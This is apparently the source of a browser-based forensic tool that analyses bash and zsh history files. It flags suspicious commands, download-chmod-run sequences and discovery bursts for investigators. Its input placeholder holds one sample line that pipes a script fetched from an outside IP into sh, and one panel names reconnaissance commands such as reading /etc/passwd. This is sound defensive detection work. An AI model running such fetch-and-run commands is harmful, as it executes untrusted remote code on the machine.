import { useMemo, useState } from 'react';
import { Download, Save } from 'lucide-react';
import { ActionBar, Badge, KV, Notice, Panel, SeverityBadge, Stat, Tabs } from '../../components/ui';
import { VirtualTable, type Column } from '../../components/VirtualTable';
import { addTimelineEvents } from '../../db/repo';
import { extractIocs } from '../../engine/ioc';
import { MAX_COMMAND_CHARS, RULE_INFO, type CommandFinding, type Severity } from '../../engine/linux/commandRules';
import { analyzeHistory, loadHistory, type HistoryAnalysis, type HistoryEntry } from '../../engine/linux/history';
import { ipInfo } from '../../engine/logs/ip';
import type { ReadLinesResult } from '../../engine/logs/lines';
import { useAnalysis } from '../../hooks/useAnalysis';
import { downloadCsv, fileStamp } from '../../lib/export';
import { errorMessage } from '../../lib/format';
import { notify } from '../../lib/notify';
import { getPrefs } from '../../lib/prefs';
import type { ToolDef } from '../../registry/types';
import { fmtUtc, saveIocs, type SaveIoc } from '../email/shared';
import { RunStatus } from '../kit';
import { useDebounced } from '../util/shared';
import { FindingsDetail, maxSeverity, RuleCatalogue, RulesPanel, SEVERITY_FILTERS, SeverityStats, sevRank } from './commandViews';
import { num, TIMELINE_CAP, TopTable, useLogInput } from './shared';

interface Result {
  analysis: HistoryAnalysis;
  read: ReadLinesResult;
  name: string;
  evidenceId?: string;
}

type TabId = 'findings' | 'sequences' | 'commands' | 'programs' | 'rules';

const epochText = (e: HistoryEntry) => (e.epoch === null ? '—' : fmtUtc(e.epoch * 1000));
const oneLine = (s: string) => s.replace(/\s*\n\s*/g, ' ⏎ ');
const FORMAT_NAME = { bash: 'bash (time stamp lines "#epoch")', zsh: 'zsh extended history (": epoch:seconds;command")', plain: 'plain list of commands (no time stamps)' } as const;

export default function HistoryTool({ tool }: { tool: ToolDef }) {
  void tool;
  const inp = useLogInput({
    label: 'Shell history',
    placeholder: '#1700000000\nwhoami\n#1700000004\ncurl http://203.0.113.5/x.sh | sh',
    fileHint: '~/.bash_history, ~/.zsh_history or a copy of one (plain text or .gz). Time stamps are read only if the shell wrote them.',
    rows: 12,
  });
  const a = useAnalysis<Result>();
  const [tab, setTab] = useState<TabId>('findings');
  const [text, setText] = useState('');
  const [minSev, setMinSev] = useState<'all' | Severity>('all');
  const [rule, setRule] = useState('');
  const [sel, setSel] = useState<number | null>(null);
  const q = useDebounced(text.trim().toLowerCase());

  const run = () =>
    a.run(async (ctx) => {
      const s = inp.source();
      const { parse, read } = await loadHistory(s.src, { signal: ctx.signal, onProgress: (d, t) => ctx.progress(d, t * 2) });
      const analysis = await analyzeHistory(parse, { signal: ctx.signal, onProgress: (d, t) => ctx.progress(t + d, t * 2) });
      setTab('findings');
      setText('');
      setMinSev('all');
      setRule('');
      setSel(null);
      return { analysis, read, name: s.name, evidenceId: s.evidenceId };
    }, { input: inp.mode === 'file' ? 'file' : `${inp.text.length.toLocaleString()} characters` });

  const r = a.result;
  const an = r?.analysis ?? null;
  const parse = an?.parse ?? null;

  const rows = useMemo(() => {
    if (!an) return [];
    const min = minSev === 'all' ? -1 : sevRank(minSev);
    return an.parse.entries.filter((e) => {
      const f = an.findings.get(e.n);
      if (rule && !(f ?? []).some((x) => x.rule === rule)) return false;
      if (min >= 0) {
        const m = maxSeverity(f);
        if (m === null || sevRank(m) < min) return false;
      }
      return !q || e.command.toLowerCase().includes(q);
    });
  }, [an, q, minSev, rule]);

  const timed = useMemo(() => rows.filter((e) => e.epoch !== null), [rows]);
  const selected = an && sel !== null ? an.parse.entries[sel - 1] ?? null : null;

  const jump = (n: number) => {
    setText('');
    setMinSev('all');
    setRule('');
    setSel(n);
    setTab('commands');
  };
  const showRule = (id: string) => {
    setRule(id);
    setText('');
    setMinSev('all');
    setSel(null);
    setTab('commands');
  };

  const columns: Column<HistoryEntry>[] = [
    { key: 'n', header: '#', width: '70px', render: (e) => <span className="mono">{e.n}</span> },
    { key: 'time', header: 'Time (UTC)', width: '190px', render: (e) => <span className="mono">{epochText(e)}</span> },
    {
      key: 'sev', header: 'Rules', width: '110px',
      render: (e) => {
        const f = an?.findings.get(e.n);
        const m = maxSeverity(f);
        return m ? <span className="inline-flex items-center gap-1"><SeverityBadge severity={m} /><span className="text-xs text-muted">{f!.length}</span></span> : <span className="text-muted">—</span>;
      },
    },
    { key: 'cmd', header: 'Command', width: 'minmax(420px, 1fr)', render: (e) => <span className="mono" title={e.command.slice(0, 500)}>{oneLine(e.command)}</span> },
  ];

  const exportFindings = () => {
    if (!an) return;
    const out: unknown[][] = [];
    for (const e of an.parse.entries) {
      for (const f of an.findings.get(e.n) ?? []) out.push([e.n, e.line, e.epoch === null ? '' : new Date(e.epoch * 1000).toISOString(), e.stamp ?? '', f.severity, f.rule, f.title, f.match, e.command]);
    }
    downloadCsv(['entry', 'line', 'time_utc', 'stamp_as_written', 'severity', 'rule', 'title', 'matched_text', 'command'], out, `history-findings-${fileStamp()}.csv`);
  };

  const exportCommands = () => downloadCsv(['entry', 'line', 'time_utc', 'stamp_as_written', 'max_severity', 'rules', 'command'], rows.map((e) => {
    const f = an?.findings.get(e.n);
    return [e.n, e.line, e.epoch === null ? '' : new Date(e.epoch * 1000).toISOString(), e.stamp ?? '', maxSeverity(f) ?? '', (f ?? []).map((x) => x.rule).join(' '), e.command];
  }), `history-commands-${fileStamp()}.csv`);

  const toTimeline = async () => {
    if (!r) return;
    const take = timed.slice(0, TIMELINE_CAP);
    try {
      const n = await addTimelineEvents(take.map((e) => {
        const f = an?.findings.get(e.n) ?? [];
        return {
          caseId: getPrefs().currentCaseId,
          timestamp: (e.epoch as number) * 1000,
          originalTimestamp: e.stamp ?? '',
          timezone: 'UTC (epoch seconds written by the shell)',
          source: `Shell history: ${r.name}`,
          category: 'shell history',
          summary: oneLine(e.command).slice(0, 300),
          details: `Entry ${e.n}, line ${e.line}${e.lineCount > 1 ? ` (${e.lineCount} lines; only the first has its own time stamp)` : ''}. The time is when the shell recorded the command, by the clock of the source machine; it is not proof the command succeeded. ${f.length ? `Heuristic leads: ${f.map((x) => `${x.rule} (${x.severity})`).join(', ')}.` : 'No rule matched.'}`,
          evidenceId: r.evidenceId ?? null,
        };
      }));
      notify('success', 'Added to timeline', `${num(n)} command${n === 1 ? '' : 's'} added with the time stamp as written in the file${timed.length > take.length ? `; ${num(timed.length - take.length)} more matched but the limit is ${num(TIMELINE_CAP)} per action, so narrow the filter to add the rest` : ''}.`);
    } catch (e) {
      notify('error', 'Could not add events', errorMessage(e));
    }
  };

  const iocCandidates = useMemo(() => {
    if (!an || !r) return [] as SaveIoc[];
    const seen = new Map<string, SaveIoc>();
    for (const e of an.parse.entries) {
      const f = an.findings.get(e.n);
      if (!f || !f.some((x) => sevRank(x.severity) >= sevRank('medium'))) continue;
      for (const m of extractIocs(e.command.slice(0, MAX_COMMAND_CHARS), { types: ['ipv4', 'url', 'domain'], refang: false })) {
        if (m.type === 'ipv4' && !ipInfo(m.value)?.scope.isPublic) continue;
        const id = `${m.type}|${m.key}`;
        if (seen.has(id)) continue;
        seen.set(id, { type: m.type, value: m.value, confidence: 'low', notes: `Seen in shell history entry ${e.n} (line ${e.line}) of ${r.name}, in a command that matched: ${f.filter((x) => sevRank(x.severity) >= sevRank('medium')).map((x) => x.rule).join(', ')}. A command line shows what was typed; the host may be legitimate or may have been typed by mistake.` });
        if (seen.size >= 500) return [...seen.values()];
      }
    }
    return [...seen.values()];
  }, [an, r]);

  return (
    <div className="space-y-4">
      <Notice tone="warn" title="A history file is what the shell wrote, not a record of everything that happened">
        Commands appear only if the shell saved them (bash writes its history when a session ends; killed sessions, disabled history and cleared or edited files leave gaps), and time stamps exist only if the shell was set up to write them. The file shows what was typed, not whether it worked. Matches below are heuristic leads with an innocent explanation next to each; no match never means safe. Runs entirely in your browser; commands are only read as text and never run.
      </Notice>

      <Panel title="Input">
        <div className="space-y-3">
          {inp.ui}
          <ActionBar onRun={() => void run()} runLabel="Analyze history" running={a.running} disabled={!inp.ready} onCancel={a.cancel} onReset={() => { a.reset(); inp.clear(); }} />
          <RunStatus a={a} />
        </div>
      </Panel>

      {r && an && parse && (
        <>
          {parse.unsupported && (
            <Notice tone="danger" title="This looks like fish shell history, which this tool does not read">
              fish stores history as YAML-like records ("- cmd: …", "when: …"). Nothing was parsed. Export the commands as plain text first, or use another tool.
            </Notice>
          )}
          {r.read.stoppedEarly && <Notice tone="warn" title="Only part of the file was read">The reader stops after 250,000 lines or 256 MiB; everything after that point was not analysed.</Notice>}
          {(r.read.truncatedLines > 0 || r.read.replacementChars > 0) && (
            <Notice tone="warn" title="Some text was altered while reading">
              {r.read.truncatedLines > 0 ? `${num(r.read.truncatedLines)} line${r.read.truncatedLines === 1 ? ' was' : 's were'} longer than 16,384 characters and cut. ` : ''}
              {r.read.replacementChars > 0 ? `${num(r.read.replacementChars)} byte sequence${r.read.replacementChars === 1 ? ' was' : 's were'} not valid UTF-8 and shown as �. (zsh stores non-ASCII characters in a special encoding, so they can look garbled.)` : ''}
            </Notice>
          )}
          {parse.entries.length > 0 && parse.timestamped === 0 && <Notice tone="accent" title="No time stamps">The file has no time stamps (bash writes them only when HISTTIMEFORMAT is set, zsh only with EXTENDED_HISTORY). Order is the order in the file; there is no timeline.</Notice>}
          {parse.timestamped > 0 && parse.untimestamped > 0 && <Notice tone="accent" title="Some entries have no time stamp">{num(parse.untimestamped)} of {num(parse.entries.length)} entries have none (they were typed while the setting was off, or the file was edited). They are listed in file order and are not added to the timeline.</Notice>}
          {parse.outOfOrder > 0 && <Notice tone="warn" title="Time stamps go backwards">{num(parse.outOfOrder)} entr{parse.outOfOrder === 1 ? 'y has' : 'ies have'} an earlier time than the entry before. That is normal when several shells append their history as they exit, but it can also mean a clock change or an edited file. Entries stay in file order.</Notice>}
          {parse.multiLine > 0 && <Notice tone="accent" title="Multi-line entries">{num(parse.multiLine)} entr{parse.multiLine === 1 ? 'y spans' : 'ies span'} several lines. In a bash file that is either one multi-line command or later commands saved without a time stamp; the file does not say which, so such lines share the entry's time.</Notice>}
          {parse.orphanStamps > 0 && <Notice tone="accent" title="Time stamps without a command">{num(parse.orphanStamps)} time stamp line{parse.orphanStamps === 1 ? ' is' : 's are'} not followed by a command (an entry may have been removed).</Notice>}
          {parse.truncatedCommands > 0 && <Notice tone="warn" title="Very long commands">{num(parse.truncatedCommands)} command{parse.truncatedCommands === 1 ? ' is' : 's are'} longer than {num(MAX_COMMAND_CHARS)} characters; only the first {num(MAX_COMMAND_CHARS)} were checked. Padding a command is a way to push a payload past a scanner.</Notice>}

          <div className="grid grid-cols-2 gap-3 sm:grid-cols-3 lg:grid-cols-5">
            <Stat label="Commands" value={num(parse.entries.length)} sub={`${num(parse.lines)} lines, ${num(parse.blankLines)} blank`} />
            <Stat label="With time stamp" value={num(parse.timestamped)} sub={FORMAT_NAME[parse.format].split(' (')[0]} />
            <Stat label="Unique commands" value={num(an.unique)} />
            <Stat label="Flagged commands" value={num(an.flaggedEntries)} sub="low severity and above" tone={an.flaggedEntries > 0 ? 'warn' : undefined} />
            <Stat label="Time range (UTC)" value={<span className="text-sm">{parse.firstEpoch === null ? '—' : fmtUtc(parse.firstEpoch * 1000).replace(' UTC', '')}</span>} sub={parse.lastEpoch === null ? 'no time stamps' : `to ${fmtUtc(parse.lastEpoch * 1000).replace(' UTC', '')}`} />
          </div>
          <SeverityStats by={an.bySeverity} />

          <Tabs
            value={tab}
            onChange={setTab}
            tabs={[
              { id: 'findings', label: `Findings (${an.rules.length})` },
              { id: 'sequences', label: `Sequences (${an.chains.length + an.bursts.length})` },
              { id: 'commands', label: 'Commands' },
              { id: 'programs', label: 'Programs' },
              { id: 'rules', label: 'Rules' },
            ]}
          />

          {tab === 'findings' && (
            <>
              <RulesPanel rules={an.rules} itemLabel="Commands" onShow={showRule} intro={<>Format read as <span className="font-medium">{FORMAT_NAME[parse.format]}</span>. Show lists the commands behind a rule. Findings can be exported with the time stamp as written.</>} />
              <div className="flex flex-wrap gap-2">
                <button className="btn btn-sm" disabled={an.findings.size === 0} onClick={exportFindings}><Download size={13} /> Findings CSV</button>
                <button className="btn btn-sm btn-primary" disabled={iocCandidates.length === 0} onClick={() => void saveIocs(iocCandidates, `Shell history: ${r.name}`)}>
                  <Save size={13} /> Save {num(iocCandidates.length)} indicator{iocCandidates.length === 1 ? '' : 's'} from medium-or-higher commands
                </button>
                <span className="self-center text-xs text-muted">Public IPv4 addresses, URLs and domains found in those commands, saved with low confidence. Review before blocking.</span>
              </div>
            </>
          )}

          {tab === 'sequences' && (
            <>
              <Panel title={`Download, make executable, run (${an.chains.length})`}>
                <p className="mb-3 text-xs text-muted">A file that a download command mentions is made executable (chmod +x or a mode with an execute bit) within {25} entries, and is then started within the next {25}. Based on matching the file name in the text; nothing is verified. Installing a vendor binary by hand looks identical.</p>
                {an.chains.length === 0 ? <div className="text-[13px] text-muted">No such sequence found.</div> : (
                  <table className="w-full text-[13px]">
                    <thead><tr className="text-left text-xs text-muted"><th className="py-1 pr-3">File</th><th className="pr-3">Seen</th><th>Steps (entry numbers)</th></tr></thead>
                    <tbody>
                      {an.chains.map((c, i) => (
                        <tr key={i} className="border-t border-line/50 align-top">
                          <td className="mono py-1.5 pr-3 break-all">{c.file}</td>
                          <td className="pr-3">{c.complete ? <Badge tone="danger">downloaded, chmod, run</Badge> : <Badge tone="warn">downloaded, chmod (no run seen)</Badge>}</td>
                          <td><div className="flex flex-wrap gap-1.5">{c.steps.map((s, k) => <button key={k} className="btn btn-sm" onClick={() => jump(s.entry)}>{s.role} #{s.entry}</button>)}</div></td>
                        </tr>
                      ))}
                    </tbody>
                  </table>
                )}
              </Panel>
              <Panel title={`Bursts of discovery commands (${an.bursts.length})`}>
                <p className="mb-3 text-xs text-muted">Six or more discovery commands (whoami, id, uname, ifconfig, ps, cat /etc/passwd, …) of at least four different programs within twelve consecutive entries. Everybody runs these; a burst in the first minutes of a session is the pattern an intruder leaves, a burst by an administrator on a new machine looks the same.</p>
                {an.bursts.length === 0 ? <div className="text-[13px] text-muted">No burst found.</div> : (
                  <table className="w-full text-[13px]">
                    <thead><tr className="text-left text-xs text-muted"><th className="py-1 pr-3">Entries</th><th className="pr-3 text-right">Commands</th><th className="pr-3">Programs</th><th className="pr-3">Duration</th><th /></tr></thead>
                    <tbody>
                      {an.bursts.map((b, i) => (
                        <tr key={i} className="border-t border-line/50 align-top">
                          <td className="mono py-1.5 pr-3">#{b.from}–#{b.to}</td>
                          <td className="pr-3 text-right tabular-nums">{b.commands}</td>
                          <td className="mono pr-3 text-xs">{b.programs.join(' ')}</td>
                          <td className="pr-3">{b.seconds === null ? 'no time stamps' : `${num(b.seconds)} s`}</td>
                          <td><button className="btn btn-sm" onClick={() => jump(b.from)}>Show</button></td>
                        </tr>
                      ))}
                    </tbody>
                  </table>
                )}
              </Panel>
            </>
          )}

          {tab === 'commands' && (
            <Panel
              title={`Commands (${num(rows.length)}${rows.length !== parse.entries.length ? ` of ${num(parse.entries.length)}` : ''})`}
              actions={
                <>
                  <button className="btn btn-sm" disabled={rows.length === 0} onClick={exportCommands}><Download size={13} /> CSV</button>
                  <button className="btn btn-sm btn-primary" disabled={timed.length === 0} onClick={() => void toTimeline()}>
                    <Save size={13} /> {timed.length > TIMELINE_CAP ? `Add first ${num(TIMELINE_CAP)} of ${num(timed.length)}` : `Add ${num(timed.length)}`} to timeline
                  </button>
                </>
              }
            >
              <div className="space-y-3">
                <div className="flex flex-wrap items-center gap-3 text-[13px]">
                  <label className="flex items-center gap-1.5">Contains <input className="input !w-56" value={text} onChange={(e) => setText(e.target.value)} placeholder="text in the command (not a regex)" /></label>
                  <label className="flex items-center gap-1.5">Findings
                    <select aria-label="Minimum finding severity" className="input !w-auto" value={minSev} onChange={(e) => setMinSev(e.target.value as 'all' | Severity)}>
                      {SEVERITY_FILTERS.map((s) => <option key={s.id} value={s.id}>{s.label}</option>)}
                    </select>
                  </label>
                  <label className="flex items-center gap-1.5">Rule
                    <select aria-label="Filter by rule" className="input !w-auto max-w-56" value={rule} onChange={(e) => setRule(e.target.value)}>
                      <option value="">Any</option>
                      {an.rules.map((x) => <option key={x.rule} value={x.rule}>{x.rule} ({num(x.count)})</option>)}
                    </select>
                  </label>
                </div>
                {timed.length < rows.length && rows.length > 0 && <div className="text-xs text-muted">{num(rows.length - timed.length)} of the listed commands have no time stamp and will not be added to the timeline.</div>}
                <VirtualTable rows={rows} columns={columns} getKey={(e) => e.n} onRowClick={(e) => setSel(e.n)} height={420} scrollX empty="No commands match the filters." />
                {selected && (
                  <div className="rounded-lg border border-line p-3 text-[13px]">
                    <div className="mb-2 flex items-center justify-between gap-2">
                      <span className="font-semibold">Command {selected.n}</span>
                      <button className="btn btn-sm" onClick={() => setSel(null)}>Close</button>
                    </div>
                    <div className="mb-1 text-xs text-muted">Command as written in the file (evidence, unchanged)</div>
                    <pre className="mono mb-3 max-h-48 overflow-auto rounded bg-bg2 p-2 text-xs whitespace-pre-wrap break-all">{selected.command.length > 20000 ? `${selected.command.slice(0, 20000)}\n… (${num(selected.command.length - 20000)} more characters not shown)` : selected.command}</pre>
                    <KV
                      rows={[
                        ['Line in file', `${selected.line}${selected.lineCount > 1 ? ` (${selected.lineCount} lines)` : ''}`],
                        ['Time stamp as written', <span className="mono">{selected.stamp ?? '—'}</span>],
                        ['Time (UTC)', <span className="mono">{epochText(selected)}</span>],
                        ...(selected.elapsed !== null ? [['Ran for (zsh)', `${selected.elapsed} s`] as [string, string]] : []),
                        ...(selected.command.length > MAX_COMMAND_CHARS ? [['Checked', `first ${num(MAX_COMMAND_CHARS)} characters only`] as [string, string]] : []),
                      ]}
                    />
                    <div className="mt-3"><FindingsDetail findings={(an.findings.get(selected.n) ?? []) as CommandFinding[]} /></div>
                  </div>
                )}
              </div>
            </Panel>
          )}

          {tab === 'programs' && (
            <div className="grid gap-4 lg:grid-cols-2">
              <TopTable title="Programs (entries that start with them)" head={['Program', 'Entries']} rows={an.programs} />
              <TopTable title="Commands typed more than once" head={['Command', 'Times']} rows={an.repeated} />
            </div>
          )}

          {tab === 'rules' && <RuleCatalogue rules={RULE_INFO.filter((x) => x.contexts.includes('shell'))} />}
        </>
      )}
    </div>
  );
}
